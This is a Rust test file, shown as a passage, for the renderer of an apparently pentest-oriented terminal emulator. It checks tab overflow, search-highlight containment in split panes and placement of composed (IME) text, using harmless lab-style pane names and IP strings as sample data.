                saw_inv_bg = true;
            }
            if px == dawn.warn_ink.to_u32() || px == dawn.fault_ink.to_u32() {
                saw_warn_ink = true;
            }
        }
    }
    assert!(saw_inv_bg, "expected inverse background pixels on row 0");
    assert!(
        !saw_warn_ink,
        "inverse cell must not be overlaid with low-contrast semantic ink"
    );

    // 5. Narrow 800px 4-tab layout keeps active 4th tab visible; 8 tabs adds `+{hidden}` pill.
    let mut four_panes = HashMap::new();
    let mut four_tabs = Vec::new();
    for i in 0..4u64 {
        let p = Pane::new_headless(
            i + 1,
            SessionBackend::Local {
                shell: None,
                cwd: None,
            },
            Some(format!("box{i}")),
            60,
            10,
            b"",
        );
        four_panes.insert(i + 1, p);
        let mut t = Tab::new(i + 1, i + 1);
        t.custom_title = Some(format!("target-{i}"));
        four_tabs.push(t);
    }
    let mut buf800 = vec![0u32; 800 * 480];
    let hit800 = render_frame(
        &mut buf800,
        800,
        480,
        &dawn,
        &mut fonts,
        metrics,
        &four_tabs,
        3, // 4th tab active
        &four_panes,
        &BrokerSnapshot::default(),
        &mut hl,
        &CommandPalette::default(),
        &SearchState::default(),
        None,
        true,
        8,
        1.0,
    );
    assert!(
        hit800.tabs.iter().any(|&(idx, _)| idx == 3),
        "active 4th tab must remain visible at 800px: {:?}",
        hit800.tabs
    );
    assert!(hit800.new_tab_btn.is_some());

    // At minimum 480px width with 4 tabs (4th active), active tab AND overflow pill AND `+` MUST fit!
    let mut buf480 = vec![0u32; 480 * 420];
    let hit480 = render_frame(
        &mut buf480,
        480,
        420,
        &dawn,
        &mut fonts,
        metrics,
        &four_tabs,
        3,
        &four_panes,
        &BrokerSnapshot::default(),
        &mut hl,
        &CommandPalette::default(),
        &SearchState::default(),
        None,
        true,
        8,
        1.0,
    );
    assert!(
        hit480.tabs.iter().any(|&(idx, _)| idx == 3),
        "active 4th tab must stay visible at 480px minimum width: {:?}",
        hit480.tabs
    );
    assert!(
        hit480.tab_overflow_btn.is_some(),
        "overflow indicator must remain visible at 480px minimum width"
    );
    assert!(hit480.new_tab_btn.is_some());

    // With 8 tabs at 800px, active tab 6 must stay visible and overflow button must appear.
    for i in 4..8u64 {
        let p = Pane::new_headless(
            i + 1,
            SessionBackend::Local {
                shell: None,
                cwd: None,
            },
            Some(format!("box{i}")),
            60,
            10,
            b"",
        );
        four_panes.insert(i + 1, p);
        let mut t = Tab::new(i + 1, i + 1);
        t.custom_title = Some(format!("target-{i}"));
        four_tabs.push(t);
    }
    let hit_many = render_frame(
        &mut buf800,
        800,
        480,
        &dawn,
        &mut fonts,
        metrics,
        &four_tabs,
        6,
        &four_panes,
        &BrokerSnapshot::default(),
        &mut hl,
        &CommandPalette::default(),
        &SearchState::default(),
        None,
        true,
        8,
        1.0,
    );
    assert!(
        hit_many.tabs.iter().any(|&(idx, _)| idx == 6),
        "active tab 6 must remain visible inside overflow window: {:?}",
        hit_many.tabs
    );
    assert!(
        hit_many.tab_overflow_btn.is_some(),
        "expected +N overflow pill"
    );

    // Exercise each side of the compact label breakpoints with fractional DPI.
    for (logical, scale, theme, highlights) in [
        (480, 2.0, dawn, false),
        (619, 1.25, Palette::alabaster_day(), true),
        (620, 1.5, Palette::cyclorama_steel(), false),
        (719, 1.25, dawn, true),
        (720, 1.5, Palette::alabaster_day(), false),
        (759, 2.0, dawn, true),
        (760, 1.25, Palette::cyclorama_steel(), false),
    ] {
        let scaled = |px| pwn_term::ui::renderer::scaled_u32(px, scale);
        let (width, height) = (scaled(logical), scaled(320));
        let mut frame = vec![0; (width * height) as usize];
        let cells = fonts.cell_metrics(14.0 * scale as f32, 1.25);
        let hit = render_frame(
            &mut frame,
            width,
            height,
            &theme,
            &mut fonts,
            cells,
            &four_tabs,
            7,
            &four_panes,
            &BrokerSnapshot::default(),
            &mut hl,
            &CommandPalette::default(),
            &SearchState::default(),
            None,
            highlights,
            8,
            scale,
        );
        assert!(hit.tabs.iter().any(|(idx, _)| *idx == 7));
        let mut controls: Vec<_> = hit.tabs.iter().map(|(_, rect)| *rect).collect();
        controls.extend([
            hit.tab_overflow_btn.expect("overflow count"),
            hit.new_tab_btn.expect("new tab"),
            hit.hl_toggle_btn.expect("highlights"),
            hit.theme_toggle_btn.expect("theme"),
        ]);
        let mut end = 0;
        for rect in controls {
            assert!(
                rect.x >= end && rect.x + rect.w <= width,
                "{logical}px at {scale}x"
            );
            assert!(
                rect.w >= scaled(44) && rect.h >= scaled(44),
                "{logical}px at {scale}x, {rect:?}"
            );
            end = rect.x + rect.w;
        }
    }

    // 6. Search bar highlights ONLY the focused pane (matching `[N]` count), paints primary match with
    // `search_focus_bg`, and sits cleanly below the pane header row.
    let p_left = Pane::new_headless(
        10,
        SessionBackend::Local {
            shell: None,
            cwd: None,
        },
        Some("dc01".into()),
        40,
        10,
        b"first 10.10.10.161\r\nsecond 10.10.10.161\r\n",
    );
    let p_right = Pane::new_headless(
        11,
        SessionBackend::Local {
            shell: None,
            cwd: None,
        },
        Some("dc01".into()),
        40,
        10,
        b"other 10.10.10.161\r\n",
    );
    let mut sp_panes = HashMap::new();
    sp_panes.insert(10, p_left);
    sp_panes.insert(11, p_right);
    let mut sp_tab = Tab::new(1, 10);
    sp_tab.root.split_pane(10, SplitDir::Horizontal, 11);
    sp_tab.focused = 10;
    let search = SearchState {
        open: true,
        query: "10.10.10.161".into(),
        match_count: 0,
        active_match: 0,
    };
    let mut sbuf = vec![0u32; 960 * 360];
    let shit = render_frame(
        &mut sbuf,
        960,
        360,
        &dawn,
        &mut fonts,
        metrics,
        &[sp_tab],
        0,
        &sp_panes,
        &BrokerSnapshot::default(),
        &mut hl,
        &CommandPalette::default(),
        &search,
        None,
        true,
        8,
        1.0,
    );
    assert_eq!(shit.search_matches, 2);
    let left_info = shit.panes.iter().find(|p| p.pane_id == 10).unwrap();
    let right_info = shit.panes.iter().find(|p| p.pane_id == 11).unwrap();
    let count_color = |rect: pwn_term::terminal::layout::Rect, col: u32| -> usize {
        let mut n = 0;
        for y in rect.y..(rect.y + rect.h) {
            for x in rect.x..(rect.x + rect.w) {
                if sbuf[y as usize * 960 + x as usize] == col {
                    n += 1;
                }
            }
        }
        n
    };
    assert!(count_color(left_info.grid_rect, dawn.search_focus_bg.to_u32()) > 0);
    assert!(count_color(left_info.grid_rect, dawn.search_bg.to_u32()) > 0);
    assert_eq!(
        count_color(right_info.grid_rect, dawn.search_bg.to_u32()),
        0,
        "unfocused sibling pane must not paint search hits"
    );
    assert_eq!(
        count_color(right_info.grid_rect, dawn.search_focus_bg.to_u32()),
        0
    );
    // Header row of right pane (top 22px of workspace) must NOT be overlapped by search bar chrome_elevated.
    let hdr_y = (TAB_BAR_H + HORIZON_RULE_H + 6) as usize;
    let right_hdr_px = sbuf[hdr_y * 960 + (960 - 60)];
    assert_eq!(
        right_hdr_px,
        dawn.chrome_surface.to_u32(),
        "search bar must sit below the pane header strip"
    );

    // 7. Triple-split 480px minimum-width window: search overlay stays strictly contained inside
    // the focused narrow pane and never bleeds into sibling panes.
    let mut tri_panes = HashMap::new();
    for pid in [20u64, 21, 22] {
        tri_panes.insert(
            pid,
            Pane::new_headless(
                pid,
                SessionBackend::Local {
                    shell: None,
                    cwd: None,
                },
                None,
                20,
                10,
                b"hit 10.10.10.161\r\n",
            ),
        );
    }
    let mut tri_tab = Tab::new(1, 20);
    tri_tab.root.split_pane(20, SplitDir::Horizontal, 21);
    tri_tab.root.split_pane(21, SplitDir::Horizontal, 22);
    tri_tab.focused = 21; // middle pane (~118px wide at 480px!)
    let mut tbuf = vec![0u32; 480 * 320];
    let thit = render_frame(
        &mut tbuf,
        480,
        320,
        &dawn,
        &mut fonts,
        metrics,
        &[tri_tab],
        0,
        &tri_panes,
        &BrokerSnapshot::default(),
        &mut hl,
        &CommandPalette::default(),
        &search,
        None,
        true,
        8,
        1.0,
    );
    let mid_info = thit.panes.iter().find(|p| p.pane_id == 21).unwrap();
    for sib in thit.panes.iter().filter(|p| p.pane_id != 21) {
        let mut bleed = 0usize;
        for y in sib.grid_rect.y..(sib.grid_rect.y + sib.grid_rect.h) {
            for x in sib.grid_rect.x..(sib.grid_rect.x + sib.grid_rect.w) {
                if tbuf[y as usize * 480 + x as usize] == dawn.chrome_elevated.to_u32() {
                    bleed += 1;
                }
            }
        }
        assert_eq!(
            bleed, 0,
            "search bar bled {bleed}px into sibling pane {}",
            sib.pane_id
        );
    }
    let mut mid_overlay = 0usize;
    for y in mid_info.grid_rect.y..(mid_info.grid_rect.y + mid_info.grid_rect.h) {
        for x in mid_info.grid_rect.x..(mid_info.grid_rect.x + mid_info.grid_rect.w) {
            if tbuf[y as usize * 480 + x as usize] == dawn.chrome_elevated.to_u32() {
                mid_overlay += 1;
            }
        }
    }
    assert!(
        mid_overlay > 0,
        "expected compact search bar rendered inside narrow middle pane"
    );
}

#[test]
fn composed_text_is_drawn_and_inserted_at_the_input_that_has_the_keyboard() {
    let (w, h) = (900u32, 600u32);
    let palette = ThemeKind::CycloramaDawn.palette();
    let mut fonts = FontAtlas::new(None);
    let metrics = fonts.cell_metrics(16.0, 1.25);
    let snap = pwn_term::broker::model::BrokerSnapshot::default();
    let mut hl = SemanticHighlighter::new(HighlightConfig::default(), None);
    // `?25l` hides the cursor, as full-screen programs do. Composed text still needs a place.
    let pane = Pane::new_headless(
        1,
        SessionBackend::Local {
            shell: None,
            cwd: None,
        },
        None,
        40,
        10,
        b"one\r\nabc\x1b[?25l",
    );
    let panes = HashMap::from([(1, pane)]);
    let tab = Tab::new(1, 1);
    let mut frame = |modal: &CommandPalette, search: &SearchState, fonts: &mut FontAtlas| {
        let mut buf = vec![0u32; (w * h) as usize];
        let hit = render_frame(
            &mut buf,
            w,
            h,
            &palette,
            fonts,
            metrics,
            std::slice::from_ref(&tab),
            0,
            &panes,
            &snap,
            &mut hl,
            modal,
            search,
            None,
            false,
            4,
            1.0,
        );
        let cursor = hit.text_cursor.expect("typed text always has a place");
        (buf, cursor, hit)
    };

    let mut modal = CommandPalette::default();
    let mut search = SearchState::default();
    let (terminal, in_pane, hit) = frame(&modal, &search, &mut fonts);
    let grid = hit.panes[0].grid_rect;
    assert_eq!(in_pane.rect.x, grid.x + 3 * metrics.cell_w);
    assert_eq!(in_pane.rect.y, grid.y + metrics.cell_h);

    search.open = true;
    let (_, in_empty_search, _) = frame(&modal, &search, &mut fonts);
    search.query = "nmap".into();
    let (_, in_search, _) = frame(&modal, &search, &mut fonts);
    assert_ne!(in_empty_search.rect, in_pane.rect);
    assert!(in_search.rect.x > in_empty_search.rect.x);

    // The palette is on top of the search bar and takes the text first.
    modal.open_with(PaletteCategory::All, &snap, None, false, true, 4444);
    let (_, in_palette, _) = frame(&modal, &search, &mut fonts);
    assert_ne!(in_palette.rect, in_search.rect);
    assert!(modal.type_text("né\r\n日本"));
    assert_eq!(modal.query, "né日本");
    assert!(!modal.type_text("\u{7f}"));
    let (_, after_typing, _) = frame(&modal, &search, &mut fonts);
    assert!(after_typing.rect.x > in_palette.rect.x);

    // A prompt takes the text instead of the search, and says when it is a secret.
    let mut prompt = PlaceholderPrompt {
        raw_template: "login <User> <Pass>".into(),
        real_vars: Default::default(),
        display_vars: Default::default(),
        pending: vec!["<User>".into(), "<Pass>".into()],
        index: 0,
        values: Default::default(),
        current_input: String::new(),
    };
    modal.placeholder_prompt = Some(prompt.clone());
    assert!(!modal.masks_typing());
    assert!(!modal.type_text("ü"));
    assert_eq!(
        modal.placeholder_prompt.as_ref().unwrap().current_input,
        "ü"
    );
    assert_eq!(modal.query, "né日本");
    prompt.index = 1;
    modal.placeholder_prompt = Some(prompt);
    assert!(modal.masks_typing());
    let (_, in_prompt, _) = frame(&modal, &search, &mut fonts);
    assert_ne!(in_prompt.rect, after_typing.rect);

    // Composed text changes pixels in its own line only, also when it is wider than the window.
    let mut draw = |text: &str, caret| {
        let mut buf = terminal.clone();
        render_preedit(
            &mut buf, w, h, &palette, &mut fonts, &in_pane, text, caret, 1.0,
        );
        let changed: Vec<u32> = (0..w * h)
            .filter(|&i| buf[i as usize] != terminal[i as usize])
            .collect();
        for i in &changed {
            let y = i / w;
            assert!(y >= in_pane.rect.y && y < in_pane.rect.y + in_pane.rect.h);
        }
        (changed.iter().map(|i| i % w).min(), changed.len())
    };
    assert_eq!(draw("", None), (None, 0));
    let (left, without_caret) = draw("にほん", None);
    assert_eq!(left, Some(in_pane.rect.x));
    let (_, with_caret) = draw("にほん", Some(0));
    assert_ne!(with_caret, 0);
    assert_ne!(without_caret, 0);
    let (left, _) = draw(&"日本語".repeat(200), Some(3));
    assert_eq!(left, Some(0));
}
